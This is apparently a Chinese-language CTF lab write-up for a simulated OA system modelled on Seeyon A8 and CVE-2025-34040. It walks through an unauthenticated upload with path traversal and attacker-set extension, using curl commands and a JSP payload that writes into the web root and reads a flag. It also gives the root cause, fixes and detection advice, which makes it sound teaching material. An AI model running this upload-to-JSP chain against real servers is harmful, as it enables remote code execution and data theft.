# WriteUp · 17A Anvil Ops 工单附件（未认证）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Anvil Ops 协同办公（虚构品牌，前端锚点为致远 OA A8，见 `docs/evidence/seeyon-oa-a8.md`） |
| 栈 | Java 17 + Servlet 3.1 + Tomcat 9.0（`tomcat:9.0-jdk17-temurin`），JSP 由 Jasper 编译 |
| 容器端口 | 宿主 `127.0.0.1:18217` → 容器 `8080` |
| 镜像名 | `upload-labs-next/anvil-17a:1` |
| flag 环境变量 | `PALA_FLAG` / `LAB_FLAG`，入口脚本写入容器内 `/flag`，权限 444 |
| 演示账号 | `zhangwei` / `Anvil@2026`（张伟，综合办公室）；另有 `liyun`、`wangzhen`、`chenli`，同一密码 |
| 验收断言 | 53 项（`checks/solve.sh`，七段：六段验收 + 清理） |

## 2. 环境与启动

```bash
# 构建（上下文是 systems/anvil-ops）
docker compose -f systems/anvil-ops/levels/17A-ticket-attach/docker/docker-compose.yaml build
# 启动
LAB_PORT=18217 docker compose -f systems/anvil-ops/levels/17A-ticket-attach/docker/docker-compose.yaml up -d
# 验收（内部会自行 up/down、跑完整六段）
LAB_PORT=18217 bash systems/anvil-ops/levels/17A-ticket-attach/checks/solve.sh
# 测后清理
docker compose -f systems/anvil-ops/levels/17A-ticket-attach/docker/docker-compose.yaml down -v
```

依赖：本地已有 `tomcat:9.0-jdk17-temurin`；构建阶段用镜像内 `javac` 编译 `shell/java` 与关卡 `src/src`，class 输出到 `webapps/ROOT/WEB-INF/classes`。运行时目录：业务附件库 `/opt/anvil/attachments`，预览缓存 `/usr/local/tomcat/anvil-preview`（入口脚本创建）。

## 3. 业务链路

1. `/seeyon/login` 登录后进入工作台：KPI（待我审批 / 我经办的 / 我发起的 / 平均办理）、待我审批表、协同待办、公文流转统计、已发事项。
2. `/seeyon/collab?new=1` 填写主题、拟稿部门、审批人、正文 → `action=create` 生成草稿。
3. 详情页 `/seeyon/collab?id=GZ-2026-0107`：公文抬头、流程条（拟稿→审核→签发→归档）、正文、公文附件、审批处理、在线预览、流转记录。
4. 拟稿人 `action=submit` → 状态「待审批」；审批人 `action=approve|reject` → 「已办结」/「已退回」，每次动作写流转记录。
5. 附件上传走 `POST /seeyon/collab/attach`（登录态 + 扩展名白名单），下载走 `GET /seeyon/attach/download`（登录态）。
6. 详情页的「在线预览」由 WPS 助手接管：页面内 `data-preview` / `data-save` 指向 `/seeyon/wpsAssistServlet`，参数为 `fileId=preview-<文号>`、`realFileType=office_doc`。

## 4. 相关源码

| 文件 | 行 | 说明 |
|---|---|---|
| `src/src/oa/WpsAssistServlet.java` | 24–25 | 预览缓存根目录 `/usr/local/tomcat/anvil-preview` |
| `src/src/oa/WpsAssistServlet.java` | 28 | `realFileType` 的校验正则：`^(wps|office|pdf)_[a-z0-9]{2,6}$` |
| `src/src/oa/WpsAssistServlet.java` | 38–42 | `doPost` 读取 `flag`、`fileId`、`realFileType`；**全程没有会话或身份判断** |
| `src/src/oa/WpsAssistServlet.java` | 60–61 | `subtype` 取参数下划线后缀作为扩展名，`new File(CACHE_ROOT, fileId + "." + subtype)` |
| `src/src/oa/CollabServlet.java` | 214–217 | 详情页把 `data-preview` / `data-save` 写进页面（产品集成配置） |
| `src/src/oa/AttachServlet.java` | 22–23、53 | 业务附件入口的扩展名白名单（doc/docx/xls/xlsx/pdf/ofd/wps）与路径字符检查 |
| `src/web/WEB-INF/web.xml` | 24 | `/seeyon/wpsAssistServlet` 的 servlet 映射 |

## 5. 根因

`WpsAssistServlet.doPost` 既不校验会话（第 38–42 行附近没有任何身份判断），又把 `realFileType` 的下划线后缀直接当作落盘扩展名（第 60 行）、把 `fileId` 原样拼进路径（第 61 行）：两条边界同时缺失，未认证请求可以让任意内容以任意扩展名落到 Tomcat 的 Web 目录内，从而被 Web 服务器当作页面执行。

三个条件缺一不可，`checks/solve.sh` 已分别验证：

- 入口无鉴权：`POST` 不带 Cookie 仍返回 `{"status":0}`；
- 扩展名可控：`realFileType=office_jsp` 通过正则，落盘名 `*.jsp`；
- 路径可控：`fileId=../webapps/ROOT/<名称>` 越出缓存目录，写进 `ROOT`。

## 6. 复现步骤

### 6.1 正常业务（浏览器）

1. 打开 `http://127.0.0.1:18217/seeyon/login`，用 `zhangwei` / `Anvil@2026` 登录。
2. `新建协同`：主题「2027 年第一季度预算执行情况复核」，部门「财务处」，审批人「张伟」，保存草稿。
3. 详情页上传 `src/seed/safety-check-plan.docx`，再点「提交审批」，状态变「待审批」，待办中心出现该文。

命令行等价：

```bash
curl -sS -c cj -d 'username=zhangwei&password=Anvil@2026' http://127.0.0.1:18217/seeyon/login -o /dev/null -w '%{http_code}\n'
# 302

curl -sS -b cj -F collabId=GZ-2026-0107 \
  -F 'file=@src/seed/budget-note.pdf' http://127.0.0.1:18217/seeyon/collab/attach -o /dev/null -w '%{http_code}\n'
# 302（合法 PDF 附件被接受）
```

### 6.2 取预览助手的缓存目录

```bash
curl -sS 'http://127.0.0.1:18217/seeyon/wpsAssistServlet?flag=get&fileId=preview-GZ-2026-0107'
```

```json
{"status":0,"fileId":"preview-GZ-2026-0107","format":"wps","cacheRoot":"/usr/local/tomcat/anvil-preview"}
```

响应里的 `cacheRoot` 是预览助手的缓存根目录，属于产品级接口返回。

### 6.3 反例：只满足一个条件不成立

```bash
# 业务入口拒绝 JSP：HTTP 400，"仅支持 DOC、DOCX、XLS、XLSX、PDF、OFD 格式的公文附件。"
curl -sS -b cj -F collabId=GZ-2026-0107 -F 'file=@note.jsp;filename=note.jsp' \
  http://127.0.0.1:18217/seeyon/collab/attach -w ' [%{http_code}]\n'

# 给扩展名但不给路径：文件落在缓存目录，Web 访问不到
curl -sS -F flag=save -F realFileType=office_jsp -F fileId=preview-neg3 \
  -F 'file=@note.jsp;filename=n.jsp' http://127.0.0.1:18217/seeyon/wpsAssistServlet
# {"status":0,"fileId":"preview-neg3.jsp",...}
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18217/preview-neg3.jsp
# 404

# 给路径但扩展名不是页面：写进去了但不执行
curl -sS -F flag=save -F realFileType=office_doc -F 'fileId=../webapps/ROOT/preview-neg4' \
  -F 'file=@note.txt;filename=n.txt' http://127.0.0.1:18217/seeyon/wpsAssistServlet
curl -sS http://127.0.0.1:18217/preview-neg4.doc   # 返回原文，不含目标内容
```

### 6.4 预期利用（未认证）

```bash
cat > cache.jsp <<'JSP'
<%@ page contentType="text/plain; charset=UTF-8" %><% out.print(new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")),"UTF-8")); %>
JSP

curl -sS -F flag=save -F realFileType=office_jsp \
  -F 'fileId=../webapps/ROOT/quarter-report' \
  -F 'file=@cache.jsp;filename=q.jsp' \
  http://127.0.0.1:18217/seeyon/wpsAssistServlet
```

```json
{"status":0,"fileId":"quarter-report.jsp","size":156}
```

```bash
curl -sS http://127.0.0.1:18217/quarter-report.jsp
```

请求里没有 Cookie、没有登录，落盘路径解析为 `/usr/local/tomcat/anvil-preview/../webapps/ROOT/quarter-report.jsp`，即 `webapps/ROOT/quarter-report.jsp`，由 Jasper 编译执行。

## 7. flag 获取与验证

```
$ curl -sS http://127.0.0.1:18217/quarter-report.jsp
<注入的 flag>
```

设置 `LAB_FLAG` 时输出对应值；`checks/solve.sh` 用 `LAB_FLAG="flag{local_$(openssl rand -hex 16)}"` 覆盖后同样通过（第 [3]、[6] 段断言直接比对 `$FLAG`）。

## 8. 修复建议

1. **入口鉴权**：`WpsAssistServlet.doPost` 首先要求有效会话（与 `CollabServlet` 一致），并对 `fileId` 校验归属（预览标识必须属于当前用户可见的公文）。
2. **扩展名由服务端决定**：不要从 `realFileType` 参数推导扩展名；类别到扩展名用固定映射表，未知类别直接拒绝。
3. **路径归一化 + 前缀校验**：`Path p = CACHE_ROOT.resolve(fileId).normalize();` 后断言 `p.startsWith(CACHE_ROOT)`；更稳妥的是不接受外部路径片段，由服务端生成 UUID 文件名。
4. **缓存目录不放 Web 根下、不可执行**：把预览缓存放到 `webapps` 之外（如 `/var/lib/anvil/preview`），并禁止 JSP 从该目录解析。
5. **上传内容校验**：对 office/pdf 文档校验魔数与结构，不只信参数与文件名。

## 9. 与真实来源的差异声明

- 本关**不是致远 A8 的真实漏洞复现**：致远 A8 的专有源码、受影响版本镜像和后台截图均未取得（见 `docs/evidence/seeyon-oa-a8.md` 第 6 节）。
- 按 [CVE-2025-34040](https://cveawg.mitre.org/api/cve/CVE-2025-34040) 的**描述语义**模拟：`wpsAssistServlet` multipart 入口、`realFileType` 与 `fileId` 两个参数校验不当、路径穿越、写入可被 Web 执行的位置、入口未认证。CVE 记录中受影响版本为 5.0–8.0sp2，本实现没有对应版本的真实构建。
- 差异：真实产品把预览缓存放在自己的部署目录体系里（目录名、级别未知），本关固定为 `/usr/local/tomcat/anvil-preview`；真实产品的文档类别取值未公开，本关用 `office_*` / `wps_*` / `pdf_*` 自建命名；真实产品是否返回 `cacheRoot` 未知，本关为可解性在 `flag=get` 响应里回显缓存根目录，并在 §3 视为产品级接口行为。
- 页面按致远 A8 的信息架构与取样配色自建（工作台卡片、公文台账列、流程条、管理页三栏），文案与代码原创，不使用致远商标与 Logo。

## 10. 检测与防御视角

- 日志：对同一接口的「无会话 + multipart」请求、`fileId` 含 `..` 或绝对路径、`realFileType` 类别后缀不在文档集合内的请求单独告警。本关相应请求可从容器日志定位（`docker compose -f docker/docker-compose.yaml logs`）。
- 检测点：`webapps/ROOT` 下出现非发布流程产生的文件；预览缓存目录与 Web 目录存在父子关系；`*.jsp` 的修改时间晚于应用发布时间。
- 防御层次：鉴权 → 服务端命名 → 目录与 Web 根分离 → 文档内容校验。只做其中一层都不够，本关的负对照已经说明「单靠扩展名」与「单靠路径」都不能同时满足两个条件。
